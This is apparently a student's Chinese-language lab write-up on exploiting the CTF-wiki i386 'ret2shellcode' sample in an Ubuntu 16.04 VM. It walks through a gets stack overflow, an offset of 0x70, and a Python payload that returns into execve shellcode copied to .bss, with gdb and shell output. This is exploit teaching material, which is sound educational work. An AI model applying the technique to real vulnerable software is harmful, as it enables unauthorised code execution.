# ret2shellcode（Ubuntu 16.04，经典 i386 样本）

> 讲义《实验 2 讲解 2026》第 26～30 页。样本是经典 i386 `ret2shellcode`：`gets` 溢出栈，`strncpy` 把输入抄到 `.bss` 的 `buf2`，返回地址覆盖成 `buf2`，执行 shellcode。22.04 上 `.bss` 是 `rw-p`，原版会 `SIGSEGV`；按老师要求，本题在 Ubuntu 16.04 虚拟机里复现原版。

## 1. 题目与来源

- 讲义：第 26～30 页。
- 样本：CTF-wiki basic-rop 的 `ret2shellcode`，本地 [`ret2shellcode`](ret2shellcode)，9708 字节。
- SHA-256：`ef0b9645c0c5609d88865f831bf2deeb3ab96348ef48fe369f14c8725b17152d`。
- 环境：VMware Workstation 17 + Ubuntu 16.04.7 Desktop i386，内核 `4.15.0-45-generic`。

22.04 上该样本 `ret` 到 `buf2` 会 `SIGSEGV`，所以不能在 WSL 或 22.04 里做；必须用 16.04 的 4.x 内核。16.04 的 32 位 ELF 带可执行栈（`GNU_STACK=RWE`）时会启用 `READ_IMPLIES_EXEC`，可读页（包括 `.bss`）一并带执行权限，这是本题成立的前提。

## 2. 样本与防护

```text
ELF 32-bit LSB executable, Intel 80386, dynamically linked,
interpreter /lib/ld-linux.so.2, not stripped
```

| 项目 | 结果 |
| --- | --- |
| Arch | i386-32-little |
| RELRO | Partial RELRO |
| Stack | No canary found |
| NX | GNU_STACK 为 RWE（等价于 checksec 的 NX disabled） |
| PIE | No PIE (0x8048000) |

`readelf -l` 里有两个 LOAD：一个 `R E`、一个 `RW`；`.bss` 从 `0x0804a040` 开始，`buf2` 在 `0x0804a080`。文件本身的 `.bss` 段不是可执行的，执行权限来自 16.04 内核的 `READ_IMPLIES_EXEC`。

## 3. 漏洞与偏移

样本结构：

```c
char buf2[100];
int main() {
    char buf[100];
    gets(buf);                 // 栈溢出
    strncpy(buf2, buf, 100);   // 前 100 字节抄到 .bss 的 buf2
    ...
}
```

`main` 的关键指令：

```asm
0804852d <main>:
  push ebp
  mov  ebp,esp
  and  esp,0xfffffff0
  add  esp,0xffffff80
  ...
  lea  eax,[esp+0x1c]   ; buf
  call gets
  ...
  call strncpy
  ...
  leave
  ret                   ; 0x080485c6
```

`buf = esp+0x1c`，经过对齐和 `-0x80` 后，`buf` 到返回地址的距离是 `0x6c + 4 = 0x70`，与讲义一致。

## 4. exploit.py

[`exploit.py`](exploit.py) 用纯 Python 3 标准库，不依赖 pwntools（16.04 的 Python 3.5 装不了当前 pwntools）：

```python
BUF2 = 0x0804a080
OFFSET = 0x6c + 4

payload = SHELLCODE + b'A' * (OFFSET - len(SHELLCODE))
payload += struct.pack('<I', BUF2)
payload += b'\n'
```

- `SHELLCODE` 是 23 字节的 `execve("/bin/sh", 0, 0)`，无 `0x00`、无 `0x0a`，能通过 `gets` 和 `strncpy`。
- `gets` 读到 `0x0a` 结束，`strncpy` 遇到 `0x00` 会截断，所以两个字节都不能出现在 shellcode 里。
- `0x0804a080` 的字节是 `80 a0 04 08`，含 `0x04`；如果用 pty 且保持规范模式，它会被当成 EOF，payload 会被截断，所以脚本改用管道。
- 写到 `buf2` 的只有前 100 字节，shellcode 必须小于 100 字节；23 字节满足。

## 5. 实测

### 5.1 环境与样本

```text
Linux ubuntu 4.15.0-45-generic #48~16.04.1-Ubuntu SMP ... i686 GNU/Linux
ret2shellcode: ELF 32-bit LSB executable, Intel 80386, dynamically linked,
interpreter /lib/ld-linux.so.2, not stripped
GNU_STACK ... RWE 0x10
```

### 5.2 `.bss` 权限

运行中的 maps：

```text
08048000-08049000 r-xp ... ret2shellcode
08049000-0804a000 r-xp ... ret2shellcode
0804a000-0804b000 rwxp ... ret2shellcode
bfd01000-bfd22000 rwxp 00000000 00:00 0 [stack]
```

`buf2` 在 `0x0804a080`，正好落在 `rwxp` 的 `0804a000-0804b000` 里，这是 16.04 `READ_IMPLIES_EXEC` 生效的直接证据。

### 5.3 ret 与 shellcode

gdb 在 `main` 的 `ret`（`0x080485c6`）处：

```text
eip = 0x80485c6
esp = 0xbffff07c
(gdb) x/wx $esp
0xbffff07c: 0x0804a080
```

`0x0804a080` 处的反汇编：

```text
0x804a080 <buf2>:       xor    %eax,%eax
0x804a082 <buf2+2>:     push   %eax
0x804a083 <buf2+3>:     push   $0x68732f2f
0x804a088 <buf2+8>:     push   $0x6e69622f
0x804a08d <buf2+13>:    mov    %esp,%ebx
...
```

说明 `strncpy` 已经把 shellcode 抄到 `buf2`，返回地址也覆盖成了 `0x0804a080`。

### 5.4 shell

```text
python3 exploit.py
No system for you this time !!!
bye bye ~id
uid=1000(jyl1st) gid=1000(jyl1st) ...
pwd
/home/jyl1st/ret2shellcode-lab
whoami
jyl1st
```

管道模式下 shell 没有 `$` 提示符，命令输出直接回来；`id`、`pwd`、`whoami` 证明已经拿到 shell。

## 6. 结论与局限

- 经典 ret2shellcode 依赖 16.04 的 `READ_IMPLIES_EXEC` 和可执行栈；22.04 上 `.bss` 为 `rw-p`，同样操作失败。
- 利用不需要泄漏地址：No PIE，`buf2` 固定为 `0x0804a080`；ASLR 不影响。
- shellcode 必须无 `0x00`、无 `0x0a`，且不超过 100 字节。
- 该做法只适用于老内核/老环境；现代系统不能直接复现原版，需要其它路线（如 ret2libc）。

## 7. 截图

截图放在 `screenshots/` 下：

| 文件 | 内容 |
| --- | --- |
| [`screenshots/ret2shellcode_01_env.png`](screenshots/ret2shellcode_01_env.png) | `uname -a`、`file`、`readelf` 的 `GNU_STACK` |
| [`screenshots/ret2shellcode_02_maps.png`](screenshots/ret2shellcode_02_maps.png) | 运行中进程的 `/proc/<pid>/maps`，`.bss` 为 `rwxp` |
| [`screenshots/ret2shellcode_03_gdb_ret.png`](screenshots/ret2shellcode_03_gdb_ret.png) | gdb 在 `0x080485c6` 的 `ret`，`[esp]=0x0804a080`，`buf2` 处的 shellcode |
| [`screenshots/ret2shellcode_04_shell.png`](screenshots/ret2shellcode_04_shell.png) | `python3 exploit.py` 后 `id`、`pwd`、`whoami` |
